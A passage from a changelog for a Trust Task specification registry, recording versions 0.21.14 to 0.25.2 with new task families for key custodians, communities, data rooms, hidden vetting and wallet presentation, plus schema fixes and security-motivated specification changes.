  `account`. Naming a context grants nothing: the VTA issues only to a consumer
  bound to the account and holding `external-auth-use` in that context.
  `vtc/storage/configs/create` item 5 addresses the account by that pair and
  never by an identifier resolved against a context of the community's own
  choosing; `unknownAccount` on create and update says so. A new invalid
  example covers a missing context.

  Breaking for the generated types: a new required member. No community could
  create a `vta-account` config before this (the one implementation refused
  every kind but `local`), so no stored config lacks it.

## 0.25.2 — 2026-10-13


### Added

- **vta/pcs**: The VTA as hidden-vetting (PCS) engine — applicant and vetter tasks (#756)

* feat(vta/pcs): the VTA as hidden-vetting (PCS) engine — applicant and vetter tasks

  A community that runs hidden vetting admits an applicant on a zero-knowledge
  proof that enough distinct eligible vetters vetted them. Every vetter and
  applicant holds a PCS secret key, and until now the member side ran only in a
  client that links the PCS library — so a wallet with no PCS implementation
  (a mobile app) could not take part at all.

  This adds the vta/pcs/* family: the VTA holds the PCS keys and runs every
  member-side operation; the client carries messages and never holds a key.

## 0.25.1 — 2026-10-12


### Added

- **provision/vta**: Add the VTA Farm claim and redeem tasks for the vta-claim trigger-link flow (#753)

* feat(provision/vta/claim): add the VTA Farm claim task for the vta-claim trigger-link flow

  The first request of the vta-claim flow (VTI-LNK-110 to 117): a wallet claims a reserved VTA from a Farm with a fresh Ed25519 did:key that becomes the VTA's administrator, and the Farm answers with the VTA DID, the operation and whether it holds the VTA for the claim check. Patterned on auth/oob/claim; bindings regenerated for Rust, TypeScript, Go and Dart.

## 0.25.0 — 2026-10-11


### Specifications

- **rooms**: Rooms/info and rooms/usage require a proof, like every other rooms/* task (#750)

Both said a proof was RECOMMENDED, on the reasoning that the room-issued chain
  is "bound to whoever the host authenticated". A room operation carries no
  session, so the only party a host can authenticate is the proof's signer. The
  chain's leaf must be that party. Without a proof there is nobody to bind it
  to, and the presentation becomes a bearer token. Every other rooms/* task
  already requires a proof for this reason. A host implementing the chain rule
  refuses an unsigned info or usage request anyway, so the RECOMMENDED was
  already unworkable.

  Breaking for a producer that sent these unsigned. Both specs are drafts.

## 0.24.2 — 2026-10-11


### Added

- **keys**: Sign-jws and sign-csr — protocol signatures from a VTA-held key (#749)

A custodian that hardens keys/sign frames every payload under its own
  opaque signing domain (vti.vta.opaque-signing.v1 || 0x00 || payload), so
  nothing signed there verifies as a protocol signature. That is the point
  of the hardening, and it also means nobody can obtain a usable JWS or a
  certificate request for a custodian-held key. A community server acting
  as an OpenID4VP verifier for swiyu and EUDI wallets needs both: a signed
  request object (typ oauth-authz-req+jwt) and proof-of-possession JWTs,
  and a PKCS#10 request to obtain an EUDI relying-party access certificate.

  Two narrow tasks where the custodian builds the protocol bytes itself, so
  the key stays custodian-held and the custodian signs only what it built:

  - keys/sign-jws/0.1: the producer sends header members and a payload
    (a JSON object, or payloadBase64Url); the custodian sets alg from the
    key type (EdDSA, ES256, ES256K, ML-DSA-44/65), refuses alg, crit, b64,
    jwk, jku and x5u, checks an x5c leaf against the key, serialises both
    halves with RFC 8785 and signs the bare JWS signing input. Audited by a
    digest of the signing input, never the payload.
  - keys/sign-csr/0.1: the producer names the subject as ordered typed
    attributes from a closed set and optional subject alternative names;
    the custodian builds the CertificationRequestInfo from those and the
    key's own public key (P-256 with ecdsa-with-SHA256, or Ed25519) and
    returns the PEM request with the key's multibase public key. No
    extension but subjectAltName is ever requested.

  Registers the signJws and signCsr device capabilities (sign-jws and
  sign-csr in 0.1). A custodian must not require sign for either; one that
  frames keys/sign under its own domain should not accept sign in their
  place, since its sign grant cannot yield a JWS or CSR.

  Bindings regenerated (Rust, TS, Go, Dart); no version bumps.

  Refs OpenVTC/verifiable-trust-infrastructure#1988



### Specifications

- **rooms**: Define the sealed record body, signed by its author and bound to its location (#747)

* spec(rooms): define the sealed record body, signed by its author and bound to its location

  records/put 0.2 already relied on "the sealed body the author signed" to
  detect a substituted blob, and blobs.schema.json defined the body's `file`
  member, but nothing defined the body itself. Without it, two clients cannot
  read each other's records, and nobody can check the signature.

  SealedRecordBody (rooms/_shared/0.1/room.schema.json) is the JSON inside
  SealedRecord.ciphertext on attributed and private rooms:

  - the open tier's title, description, body and tags;
  - an optional `file` (FileManifest);
  - `author`;
  - a Data Integrity proof by `author` (eddsa-jcs-2022, or ecdsa-jcs-2019 for
    a hardware-backed signer).

  Readers MUST verify the proof and MUST refuse a record that fails it, not show
  it with a warning.

  The body also signs its own location (roomId, key, version). The AEAD binds
  those against the host, but any member can open and re-seal a record. Without
  the signed location, a member could copy another member's body to a new key
  or version, and on a private room, where the host records no author, readers
  would attribute it to the original author. On attributed rooms, readers also
  check `author` against the author the host recorded.

  records/put 0.2 and keys/seal 0.1 point at the definition. keys/seal says a
  key holder seals what it is given and never signs for the writer. No payload
  or response schema changes, so no version moves and no generated type changes.

## 0.24.1 — 2026-10-11


### Added

- **vtc**: Wallet presentation sessions for a join — start and status (#745)

A VTC is becoming an OpenID4VP 1.0 verifier so that a swiyu or EUDI wallet
  can present an SD-JWT VC as evidence for a community join. Such a wallet has
  no DID agent: it cannot sign a Trust Task or receive a pushed document, and
  speaks only OpenID4VP over HTTPS.

  vtc/join-requests/wallet-session/start/0.1 lets the applicant, who does sign
  Trust Tasks, begin that exchange on the wallet's behalf. It opens a
  short-lived session bound to the proof signer, to one criterion version
  (named by the manifest's requirementsDigest, as submit/0.3 names it) and
  optionally to an existing join request, and returns the wallet invocation
  URI, the prefixed client_id the key-binding JWT will name, and the
  criterion's published DCQL query unchanged. The wallet-facing request_uri
  (signed JAR, RFC 9101) and response_uri (direct_post.jwt) are OpenID4VP's
  wire and outside the task.

  vtc/join-requests/wallet-session/status/0.1 lets the applicant read the
  outcome: the session state, and once presented, whether the query was
  satisfied, the holder key and which credentials were presented — never
  claim values — or, when refused, why. Only the applicant who began the
  session can read it.

  The wallet's presentation becomes evidence on the applicant's join, never
  the applicant's identity: the holder key is recorded beside the applicant
  DID, not instead of it.

  Companion specification change: trustoverip/dtgwg-vti-spec#60
  (foreign-protocol interfaces, VTI-OPS-095–099; VTI-CRD-024/025).
  Tracking: OpenVTC/verifiable-trust-infrastructure#1988.

## 0.24.0 — 2026-10-11


### Specifications

- **rooms**: An unauthorized room request is refused with the standard permissionDenied (#743)

Thirteen rooms specifications (create, epoch/{commits,mint,prune},
  keys/open, keys/present 0.1 and 0.2, owner/{claim,transfer},
  records/{curate,get,list,put} 0.1) declared a task-specific
  `<slug>:notAuthorized` for a failure the framework already names: an
  authorization refusal is the standard `permissionDenied` (SPEC §7.2, §8.3).
  The extended code shadowed it, so a consumer switching on
  `permissionDenied` never matched it, and a party that did not recognise it
  degraded it to `taskFailed` (§8.5), a worse signal than the code it
  duplicated. The later rooms specifications (records/put 0.2 onward) already
  use the standard code, as the reference room host does for every version.

  Each withdrawn declaration's condition is kept as one sentence at the end of
  the specification's Conformance section, naming `permissionDenied`. Same
  correction as `vta/app-state:permissionDenied` in 0.11.3.

  Breaking for trust-tasks-rs: the thirteen `error_codes::NOT_AUTHORIZED`
  constants are removed from the generated rooms modules. A consumer emitting
  one should emit `StandardCode::PermissionDenied` instead.

## 0.23.9 — 2026-10-10


### Added

- **external**: VTA external accounts — management, credential issuance and Sui signing (#740)

* feat(external): VTA external accounts — management, credential issuance and Sui signing

  Adds the external/* family: external/accounts/{list,get,create,update,secret/set,bindings/grant,bindings/revoke,setup,probe,keys/rotate,suspend,resume,archive,restore,delete}/0.1, external/credentials/issue/0.1 and external/sign/0.1, with shared shapes and family conventions in external/_shared/0.1.

  A key custodian holds an identity at a third party and never releases its key or secret. Integrations bound to the account get short-lived credentials the custodian obtained and downscoped itself, sealed to the caller, or signatures over Sui transactions the custodian decoded and checked against an allow-list. Every model pins the custodian's verification material at the provider, so none needs the custodian to be reachable from the internet; plain OIDC discovery federation is excluded for that reason.

- **rooms**: Files in data rooms, and VTC room storage administration (#739)

* spec(rooms): shared file and blob types

- **auth/oob**: Add the auth/oob out-of-band sign-in Trust Task family (#738)

* feat(auth/oob): add the auth/oob out-of-band sign-in family

  Eight Trust Task specifications for out-of-band sign-in started by a
  trigger link: request, claim, prove, identify, respond, grant, redeem
  and cancel, with a shared auth/oob/_shared/0.1 component (closed
  purpose and mode lists, handle, key, number, origin, requester), the
  family conventions, and the binding note defining the sign-in trigger
  link (VTI-LNK) in place of the trusttasks://oob scheme.

## 0.23.8 — 2026-10-05


### Specifications

- **vtc/vetting**: A drip tick is a time window, and publish refuses a changed signer or a second criterion (#734)

* spec(vtc/vetting): a drip tick is a time window, and publish refuses a changed signer or a second criterion

  Three holes in hidden vetting's community half, all draft edits in place
  (SPEC §5.2):

  - pcs-tokens/0.1: `tick` was the vetter's own schedule counter, so "once per
    tick" bounded nothing — a vetter could draw tick 1, 2, 3 … in the same
    minute, and the drip, whose purpose is the velocity cap, was unbounded.
    A tick is now a window: tick `t` (t ≥ 0) of a label is
    [start + t·tickLength, start + (t+1)·tickLength), where a label starts at
    00:00:00Z on the first day of its month (`token/<YYYY-MM>`) or on the
    event's `startDate` (`token/event/<id>`). A tick that has not begun is
    refused with the new `pcs-tokens:tickNotYet` (retryable); a begun, unserved
    tick stays drawable once (catch-up), so a member draws at most dripPerTick
    × ticks begun. Zero-based because the schema's `minimum` is 0, which keeps
    the generated `tick: u64` unchanged.
  - hidden/publish/0.1:
    - `tickLength` (ISO 8601 days/hours, at least PT1H, default P3D) in the
      payload, and required in `stored` and `published`; a configuration stored
      before it existed reads as P3D.
    - `signerChanged`: stored keys that differ from what the current signer
      derives are refused rather than silently replaced (every enrolled vetter's
      credential would stop verifying). Re-keying is the explicit
      withdraw-then-publish, under a new period.
    - `otherCriterion`: hidden vetting runs on at most one criterion, because
      enrolment, the drip and the challenge are served from one configuration.
  - hidden/show/0.1: `stored` and `published` carry `tickLength`.

  Bindings regenerated (Rust, TS, Go, Dart).

## 0.23.7 — 2026-10-05


### Added

- **keys/sign-sshsig**: SSHSIG signing without exporting the key (#732)

* feat(keys/sign-sshsig): SSHSIG signing without exporting the key

  git's SSH commit signing (gpg.format = ssh) calls a gpg.ssh.program to
  produce an SSHSIG signature. A producer whose key lives with a custodian
  today has to take the key out with keys/export-secret to do that, and
  keys/sign cannot stand in: since the opaque-signing hardening a custodian
  frames caller bytes under its own domain tag, so the signature never
  verifies as SSHSIG — which is the point of that hardening.

  keys/sign-sshsig/0.1 takes a digest, a namespace and a hash algorithm.
  The custodian builds the PROTOCOL.sshsig signed data itself and signs
  that, so every signature begins with the SSHSIG magic and is usable as
  nothing else. The message never travels; the key never leaves. EdDSA and
  ES256 only — the key types SSHSIG defines a signature for.

  Registers the signSshsig device capability (sign-sshsig in 0.1) beside
  sign: a custodian must not require the general oracle for this task, and
  may restrict namespaces and rate.

  Bindings regenerated (Rust, TS, Go, Dart); no version bumps.

## 0.23.6 — 2026-10-05


### Added

- **vtc**: Hidden vetting can be read and withdrawn, and an event approver names themselves (#729)

Hidden-vetter admission had an on switch (vtc/vetting/hidden/publish/0.1)
  and no way to turn it off or to see what was in force.

  - vtc/vetting/hidden/withdraw/0.1: an administrator removes one criterion's
    hidden-vetting parameters and republishes its manifest entry without them.
    The criterion's named vetting is untouched. Idempotent: a criterion with
    none answers withdrawn: false, not an error. Enrolment rows and the
    spent-token ledger are not deleted, and republishing later derives the
    same keys.
  - vtc/vetting/hidden/show/0.1: an administrator reads the stored
    configuration (events' approvedBy and graceDays included, which the
    manifest omits), the published configuration, the current digest, and
    counts only: enrolled vetters per live class label, and per event its
    groupSize against groupFloor with derived approved/live. The community
    MUST NOT disclose which members enrolled or asked. This is the companion
    read publish/0.1 anticipated: because publish replaces events wholesale,
    re-publishing from the manifest un-approves live events.
  - vtc/vetting/hidden/publish/0.1 (draft, edited in place): an approvedBy
    that is new or changed must name the publishing signer's principal
    (approverNotSigner); an unchanged stored value may be re-sent by any
    administrator so a re-publish keeps approvals; an approver who asked to
    vet at the event is refused (approverInEvent). Publish and withdraw
    SHOULD be audited with who, which criterion and the deltas, never a
    reason.

  Rust, TypeScript, Go and Dart bindings regenerated.

## 0.23.5 — 2026-10-03


### Added

- **git-ns**: Job/list 0.2 lists closePullRequest jobs (#727)

git-ns/bridge/job/0.5 added the closePullRequest kind, but job/list 0.1's
  JobKind is a closed response enum of the seven 0.4 kinds, so a VTC could not
  list those jobs to a strict consumer. 0.2 adds closePullRequest to JobKind and
  an optional row member `number` (the pull request closed; requires `repo`).
  The request is unchanged. Regenerated Rust, TS, Go and Dart bindings.

## 0.23.4 — 2026-10-03


### Documentation

- **git-ns**: Single-administrator mode may waive the self-grant rule (#725)

Fixed rule 7 of git-ns/right/grant 0.3 named break-glass as the one way
  an actor records an elevated right for themselves. In a community run by
  one person there is nobody to make those grants or to ratify a
  break-glass, so the rule left its administrator unable to own what they
  create or adopt, or to reseat a namespace to themselves.

  Add a narrowly scoped exception in git-ns/right/grant 0.3 (new section
  "The single-administrator waiver"): a VTC its host operator has
  configured for single-administrator operation (a host-level setting
  outside community policy; VTI-APV-022 in the VTI specification) MAY
  waive rule 7 for one operation when no other party is eligible to make
  the grant. When it does it MUST require an operation-bound step-up,
  MUST record a highest-severity audit event before the record (refusing
  if it cannot), and MUST mark the record and the response (payload ext);
  the record counts toward the last-owner and last-admin invariants. With
  any other eligible party the rule applies unchanged.

  repo/create 0.3, namespace/reseat 0.3 and drift/resolve 0.3 refer to
  the waiver where they apply rule 7. Prose only, in place on draft specs
  (SPEC 5.2); no schema change, since every affected response already
  carries the open ext member.

## 0.23.3 — 2026-10-03


### Added

- **git-ns**: Bridge event 0.4 pullRequestOpened and job 0.5 closePullRequest (#723)

A VTC community can restrict who may open pull requests on its governed
  repositories. The bridge reports each pull request opened or reopened
  (git-ns/bridge/event 0.4, new pullRequestOpened variant); when the VTC's
  pull-request policy does not allow the author, it sends the bridge a
  closePullRequest job (git-ns/bridge/job 0.5), which posts the community's
  message as a comment and closes the pull request, idempotently.

  Owners, maintainers and the bridge are always allowed; a reopen by an
  owner or maintainer is an override. The gate is hygiene, not the merge
  gate: the required commit-trust check remains the security control.

  Regenerated Rust, TypeScript, Go and Dart bindings.

## 0.23.2 — 2026-10-03


### Added

- **vtc**: Live admin console events — a hint-only subscription (#721)

Adds vtc/admin/events/subscribe/0.1 and vtc/admin/events/event/0.1, and
  the HTTPS binding 0.3 that carries them.

  A console opens one live channel per session with a signed subscribe
  naming the topics it renders (actions, acknowledgements, joinRequests,
  members, singleAdminMode, config). The community answers with the
  #response as the first document on a stream, then sends event documents
  that are hints only: a topic, a time, a resume token, and for the badge
  topics the caller's count. A hint MUST NOT carry record data, record
  identifiers or personal data; the console re-fetches through the
  existing signed reads, so authorization stays on every read and the
  stream can neither leak a record nor grant a read. Each topic is sent
  only to a caller who could perform its read, checked per hint; a
  shrinking topic set ends the stream rather than silently narrowing it.
  Resumption is in-band (`since`), an unknown token is never an error,
  and the console must show live/offline from a signal that can go false
  (heartbeat interval in the response). Polling stays the fallback.

  HTTPS binding 0.2 said it defined no streaming variant, so 0.3 adds
  §2.1 streamed responses: Accept: text/event-stream on the ordinary
  POST; refusals stay JSON and never open a stream; the #response is the
  first SSE event; one complete document per single data: line, no
  event: field; SSE id carries the task's resume token; heartbeats are
  SSE comments; resumption is in-band only, with Last-Event-ID a
  cross-check (mismatch is malformedRequest); either side may close, a
  close is not cancellation, no error is sent after the #response, and a
  stream ends no later than the bearer credential that opened it. Native
  EventSource reconnection (a bodiless GET) is deliberately not offered:
  every (re)connection is a freshly signed request. Registered in
  website/assets/bindings.js. No framework change was needed.

## 0.23.1 — 2026-10-03


### Added

- **vtc**: Cooling-off actions, a reduction-pending notice and an offline-write record type (#719)

Three gaps the VTC implementation (OpenVTC/verifiable-trust-infrastructure#1920)
  found in the vtc/admin/actions family.

  vtc/admin/actions/_shared/0.2 adds the cooling-off action. A removal of an
  administrator with no third party to consent is parked for a cooling-off
  period and lands by itself unless its requester cancels. 0.1 could only say
  that by omitting threshold and expiresAt against its own prose and carrying
  the landing time in ext. 0.2 adds category coolingOff, landsAt (when it lands),
  cancellableBy (requester), closedReason landedAfterCoolingOff, and callerRole
  subject, so the administrator being removed can see the action. list, show,
  cancel and acknowledge 0.2 re-point at _shared 0.2; their request payloads
  and error codes are unchanged.

  vtc/members/authority-reduction-pending-notice/0.1 tells the subject that a
  reduction is cooling off, before it lands. The subject cannot block it,
  because a veto held by the subject would protect a compromised subject. One-way,
  proof REQUIRED.

  vtc/operator/offline-write/0.1 is a record type, never sent. An acknowledge
  action for an operator's offline write (vtc admin emergency-bootstrap and its
  siblings) names it as typeUri and carries the record as payload. Before, there
  was no Type URI to name, because those commands are not Trust Tasks.
  sideEffects none. It follows the registry's existing never-sent-on-its-own
  documents (auth/step-up/approver/attest, auth/signing-key/authorize).

## 0.23.0 — 2026-10-03


### Specifications

- **git-ns**: Activity/list 0.1 declares the `source` its ActivityItem requires (#718)

`$defs/ActivityItem` listed `source` in `required` but defined no `source`
  property, under `additionalProperties: false`. No item could validate, so no
  non-empty `git-ns/activity/list/0.1#response` could either: a consumer that
  validates rejected every conforming response. The `Source` enum (`audit` |
  `job`) was defined in `$defs` but never referenced. The spec prose, its
  examples and the one implementation (the VTC) all carry `source`; only the
  schema lost it. The property now references `#/$defs/Source`.

  The spec is a draft and the change makes the schema accept the wire its prose
  and implementation already use, so it is edited in place (SPEC §5.2).

  The registry's unsatisfiable-schema lint (added after
  `provision/integration/0.3`, #326) checked only the root and
  `$defs.Response`, so an item definition reached through `Response.items`
  went unseen. It now walks every subschema closed by
  `additionalProperties: false`; against main it reports exactly this defect
  and nothing else.

  Breaking for Rust: the generated `ActivityItem.source` was an untyped
  `serde_json::Value` (the codegen's fallback for a required member with no
  schema) and is now the generated `Source` enum. Go and Dart gain a typed
  `source` field; TypeScript gains it on the interface and the embedded schema.

  Reported by the VTA browser plugin's schema-satisfiability test against
  @openvtc/trust-tasks 0.22.7.

## 0.22.7 — 2026-10-02


### Added

- **vtc**: Administrator action list, approver-device step-up, and role-based authority (#714)

* feat(vtc): administrator action list, approver-device step-up, and role-based authority

  Wire shapes for role-based administration at a community, the N-of-M
  approval action list, and an approver device as a re-authentication factor.
  Requirements: trustoverip/dtgwg-vti-spec#51 (VTI-APV-016 - 021,
  VTI-ACL-035 - 037, VTI-VTC-022 - 023). Design:
  OpenVTC/verifiable-trust-infrastructure docs/05-design-notes/
  vtc-{action-list,approver-step-up,admin-roles}.md.

  Action list (new family vtc/admin/actions):
  - _shared/0.1 Action (category approval|acknowledge|queue, status, threshold,
    approvals, summary rendered from the digested payload via JSON Pointers,
    templateDigest, per-approver challenge).
  - list/0.1 (views waitingForMe|requestedByMe|history|all, counts for the
    console badge), show/0.1, cancel/0.1, acknowledge/0.1.
  - A parked operation is answered with the existing trust-task-next-step/0.1
    (continuation proceed, expects vtc/admin/actions/show/0.1).
  - task-consent/decision/0.2: optional evidence (webauthn | approverSigned)
    and actionId; the document proof stays the approver's own.

  Approver step-up (new family auth/step-up/approver):
  - attest/0.1, the approver's signed statement (purpose stepUp|decision|enrol),
    carried embedded.
  - invite/0.1, redeem/start/0.1, redeem/finish/0.1, enroll/0.1 (self-service
    from an existing factor, subject's own signature), list/0.1, revoke/0.1,
    _shared/0.1 Approver.
  - auth/step-up/approve-request/0.4 (accepts, approvers) and
    approve-response/0.6 (approverSigned evidence).
  - vtc/install/claim/{start,finish}/0.3: claim under an existing DID with an
    approver instead of a passkey.

  Roles and capabilities:
  - acl/_shared/0.2 AclEntry with explicit act, keys and capabilities
    (VTI-ACL-006 - 008, -020), optional approve and approveCapabilities,
    resource-qualified capability grants (VTI-ACL-035), delegatedBy.
  - acl/{grant,update,show,list,revoke,change-role}/0.2 on AclEntry 0.2.
  - New family vtc/roles: _shared/0.1 RoleDefinition (a role is a ceiling),
    define/0.1, list/0.1, show/0.1, delete/0.1.

  All four bindings regenerated (Rust, TS, Go, Dart); check-bindings agrees.

## 0.22.6 — 2026-10-02


### Added

- **auth/signing-key**: Enroll 0.2 — the identity's own authorization, and key replacement (#712)

auth/signing-key/enroll/0.2 adds two optional members to 0.1:

  - authorization: a complete auth/signing-key/authorize/0.1 document (new),
    issued and signed by identityDid, addressed to the consumer, whose payload
    is the enrolment's payload with authorization removed. A valid one is the
    authority evidence of control over identityDid in place of an
    operation-bound step-up. For a holder who signs in with a key its agent
    holds (a VTA wallet persona) and has no passkey at the consumer, it is the
    only evidence available, and it is the stronger of the two.
  - replaces: an active delegation of the same identity revoked in the same
    critical section as the enrolment. At the consumer's cap a holder whose
    other keys live on browsers it no longer has could neither list nor revoke
    them — both need a working key — and so could not enrol at all.

  tooManyKeys gains details.activeKeys, listed only once the enrolment's
  authority evidence has been accepted. New codes: authorizationInvalid,
  replaceNotFound (one answer for every reason). The cap is decided after the
  evidence and standing, counting a replaced key as gone. Producers SHOULD mint
  a new key per enrolment: an expired delegation still answers
  alreadyEnrolled.

  authorization is an open object in the enroll schema on purpose: its proof
  covers every member, so a binding must not narrow it to a typed struct that
  drops one before verification.

## 0.22.5 — 2026-10-02


### Added

- **vtc/join-requests**: A criterion states its admission, so any join policy is expressible (Keyring VTI-13) (#710)

* feat(vtc/join-requests): a criterion states its admission, so any join policy is expressible (Keyring VTI-13)

  A community's join criteria could not express its join policy. A criterion
  was a DCQL query (presentation-definition) with optional vetting, so it could
  not say:
  - that nothing is required: DCQL asks for at least one credential, so an
    open community had to delete every criterion;
  - that a submission meeting it is reviewed rather than admitted;
  - that an invitation is required, outside `vetting`;
  - whose credentials count.
  And submit decided against an unseen "active join policy", so an applicant
  could not tell an automatic path from a queue.

  A criterion is now one way into the community: what it requires and how a
  submission meeting it is decided.
  - vtc/_shared/0.2 schema-registry: AcceptsCriterion gains `admission`
    (REQUIRED: automatic | review), `credentialIssuers` (community | recognised
    | any, with `query`) and `invitationRequired`. `query` becomes OPTIONAL.
  - vtc/schemas/accepts/register, show, list 0.2: adopt it.
    register/0.2 adds `unsupportedRequirement`.
  - vtc/join-requests/manifest/0.3: `admission`, `credentialIssuers` and
    `invitationRequired` on Criterion; `presentationDefinition` OPTIONAL;
    `requirementsDigest` REQUIRED on every criterion. Criteria are listed in the
    order the community decides by. An empty list means no applications are
    accepted.
  - vtc/join-requests/submit/0.3: `criterion` names the criterion by digest. A
    submission naming none is decided under the first criterion it meets.
    Deciding is stated normatively. Not meeting a criterion never admits;
    `review` refers and never admits by itself; `automatic` admits unless the
    community refuses or refers on recorded grounds outside its criteria.
    Nothing outside a criterion admits anyone. New codes `criterionUnknown` and
    `notAccepting`.

  The specifications state no default criterion and prefer none. Open
  admission, review only (where invitations and trusted credentials admit no
  one), invitation only, credential-gated, vetted, and any combination or set
  of alternatives are expressed the same way, and each community's
  administrators choose. Earlier versions are unchanged.

  Bindings regenerated (Rust, TS, Go, Dart).



### Specifications

- **vtc/join-requests/status**: An approved applicant can ask for its credentials again (#709)

* spec(vtc/join-requests/status): an approved applicant can ask for its credentials again

  An approved join is not finished until the membership credential reaches the
  applicant, and nothing in the family could say it had not, or ask for it again.
  In the field a persona was approved, listed as a member, and stayed Pending in
  its client: the credential push was lost, and a poll answering `approved` sent
  nothing.

  status/0.1 (draft, in place):
  - request `resendCredentials`: ask for the already-issued credentials again.
  - response `credentialsDelivered` (on `approved`): whether the community holds
    the applicant's acknowledgement.
  - response `credentialResend` (`queued` | `notNeeded` | `rateLimited`) and
    `retryAfter`. Absent after the flag means the consumer does not support it.
  - A re-delivery MUST send what was issued and MUST NOT issue anew; it goes to
    the request's applicant only, and the consumer rate-limits it.
  - `sideEffects` moves from `none` to `mutating`, so the task declares
    `issuedAtRequirement: REQUIRED` and carries an `## Authorization` section:
    ownership of the request.

  All four bindings regenerated.

## 0.22.4 — 2026-10-01


### Added

- **vta/webvh/dids/create**: 1.1 states `serverless` in the response (#702)

* feat(vta/webvh/dids/create): 1.1 states `serverless` in the response

  A serverless DID exists only in the VTA until the caller serves its first log
  entry. In 1.0 the response says so only by leaving out `serverId`. A client
  that missed the absence went on to resolve a DID nobody serves, and failed later
  with an error naming the DID rather than the cause (Keyring VTI-20: a persona
  minted on a VTA with no hosting server registered got through whoami, contexts,
  mint and key borrow before failing).

  1.1's response REQUIRES `serverless`. It is true exactly when the request named
  no `serverId`, and then the response carries `logEntry` and no `serverId`. A
  producer reads it rather than inferring it. 1.1 is a new version rather than an
  edit to 1.0 because 1.0's response refuses unknown members; both stay draft
  (SPEC §5.2 permits the required member as a MINOR at draft). The request schema
  is unchanged.

  Bindings regenerated (Rust, TS, Go, Dart).

## 0.22.3 — 2026-10-01


### Specifications

- **vtc/members**: Step-up passkey notice tells a member who enrolled or revoked one for them (#700)

Models vtc/members/step-up-passkey-notice/0.1 on git-ns/right/break-glass-notice: a
  one-way, unsolicited notice with no reply. Covers auth/passkey/enroll/invite and
  auth/passkey/revoke/finish acting on a member's stepUp credential, naming the
  event, the credential id, who acted, and when, with an optional admin reason -
  so an administrator (or an attacker using that standing) enrolling or revoking a
  step-up passkey for a member is never silent.

## 0.22.2 — 2026-10-01


### Specifications

- **vtc/endorsements**: Community identity checks are vetted/1 statements (#697)

Reverse the reserved IdentityVerificationCredential design of #695. The
  registry's vetted/1 (trustoverip/dtgwg-vsc-registry#24) now admits the
  community itself as issuer, so a community records its own identity checks as
  a vetted/1 statement rather than minting a separate credential type. All
  affected specs are `draft` and change in place.

## 0.22.1 — 2026-09-30


### Specifications

- **vtc/endorsements**: IDVC issuance and reserved type values, matching VTI (#695)

Describe what the implementation (OpenVTC/verifiable-trust-infrastructure#1859)
  does. All affected specs are `draft` and change in place.

## 0.22.0 — 2026-09-30


### Specifications

- Conform vetting, member and endorsement credentials to DTG VSC/VAC and the predicate registry (#691)

* spec(vetting)!: conform vetting credentials to DTG VSC/VAC and the predicate registry

  The credentials the vetting family defines now follow the latest DTG
  Credentials Core Specification and the DTG VSC predicate registry. All
  affected specifications are `draft`, so they change in place (SPEC §5.2).

  Vetting Statement (vetting/session, vtc/vetting/revoke-statement): no longer
  an `EndorsementCredential`. It is a Verifiable Statement Credential —
  `type` [VerifiableCredential, DTGCredential, StatementCredential], `@context`
  [credentials/v2, https://registry.trustoverip.org/dtg/context/v1],
  `issuerScope` directed or public, `taskContext` and `taskDigestMultibase`
  both REQUIRED — with `credentialSubject.predicate`
  https://registry.trustoverip.org/dtg/vsc/vetted/1 and the vetting body in
  `credentialSubject.object.value`. The body's `type` member is gone; the
  predicate carries the meaning. The example's statement digest is recomputed.

## 0.21.16 — 2026-09-30


### Added

- **specs**: Trust Tasks for the remaining VTA/VTC REST-only surfaces (#692)

Three REST operations had no Trust Task spec: vta/metrics/show/0.1 (the
  VTA's Prometheus-shaped metrics, admin-only, reusing did-management's
  shared MetricsSnapshot shape), vta/attestation/mnemonic-status/0.1 (the
  super-admin check of the one-time mnemonic export window), and
  vtc/vetting/hidden/publish/0.1 (turning on, or rotating, hidden-vetter
  admission for a criterion).

  auth/sign-out, community/branding, community/requested-attributes,
  vetting/vetters (list), vetting/auto-grant and vetting/revocations
  already have specs matching their REST routes; no gap there.

  Regenerated Rust, TypeScript, Go and Dart bindings.

## 0.21.15 — 2026-09-29


### Added

- **vtc**: Pairwise revoke authorization and admin-resend for vetters (#689)

vtc-service kept two REST-only doors because no Trust Task spec expressed
  them: relationships/revoke's DELETE route accepts a VrcRevokeAuthorization
  proving control of a pairwise relationship DID, and vetting/vetters/resend
  kept an admin route for resending another member's grant.

  - vtc/relationships/revoke/0.2 adds an optional pop, a proof of possession
    by the relationship's issuerDid bound to this document and to the edge,
    mirroring vtc/relationships/publish/0.2's pop. 0.1 is unchanged and not
    retired.
  - vtc/vetting/vetters/resend/0.2 adds an optional memberDid so an
    administrator can resend a named member's live grant, requiring the
    community-administrator capability. 0.1 is unchanged and not retired.

  vtc/endorsements/{list,show,revoke} already exist and already match their
  REST routes; no gap there.

  Regenerated Rust, TypeScript, Go and Dart bindings.

## 0.21.14 — 2026-09-29


### Added

- **git-ns**: Administrator reads as Trust Tasks (#686)

* feat(git-ns): administrator reads as Trust Tasks

  Six VTC git-ns console REST reads had no Trust Task equivalent: the admin
  console's Repos plugin (rights, jobs, projection, accounts) and activity
  feed were served only over a bearer admin session, with no signed,
  transport-agnostic path.

  New specs:

  - git-ns/right/list/0.1 — the whole-community rights picture (recorded and
    v0.1 role-derived grants), each row's subjectMember/granterDeparted.
    A new spec rather than a git-ns/view revision: the role-derived rows are
    not RightRecords (no granter, no grant time) and the administrative
    membership facts are not member-facing, so folding them into view/0.5's
    shared RightRecord would widen every other consumer of that component.
  - git-ns/right/issued-by-departed/0.1 — recorded rights grouped by a
    departed granter, alongside the community's cascade_on_departure policy.
  - git-ns/bridge/job/list/0.1 — the bridge job queue, scoped to administered
    namespaces like git-ns/namespace/list and git-ns/repo/list.
  - git-ns/projection/show/0.1 — what is published to the Trust Registry,
    and how many records the next reconciliation pass will change.
  - git-ns/account/list/0.1 — every member's linked forge account,
    community-wide, since git-ns/view only returns the caller's own.
  - git-ns/activity/list/0.1 — rights changes, drift and bridge jobs
    interleaved into one timeline, scoped like the namespace/repo listings.

  All six declare proof REQUIRED, an Authorization section naming either the
  community-administrator capability (rights, issued-by-departed,
  projection, accounts — matching the REST handlers' SuperAdminAuth gate) or
  namespace-administrator standing (jobs, activity — matching the namespace
  and repo listings' pattern), and a cursor/limit paged list shape.
  git-ns/_shared/0.5 adds AdminRightRow and RightOrigin, the row shape right/list
  and right/issued-by-departed share.

  Regenerated all four bindings (Rust, TypeScript, Go, Dart).

- **auth**: Proxied authenticate and session-key refresh (#687)

## Summary

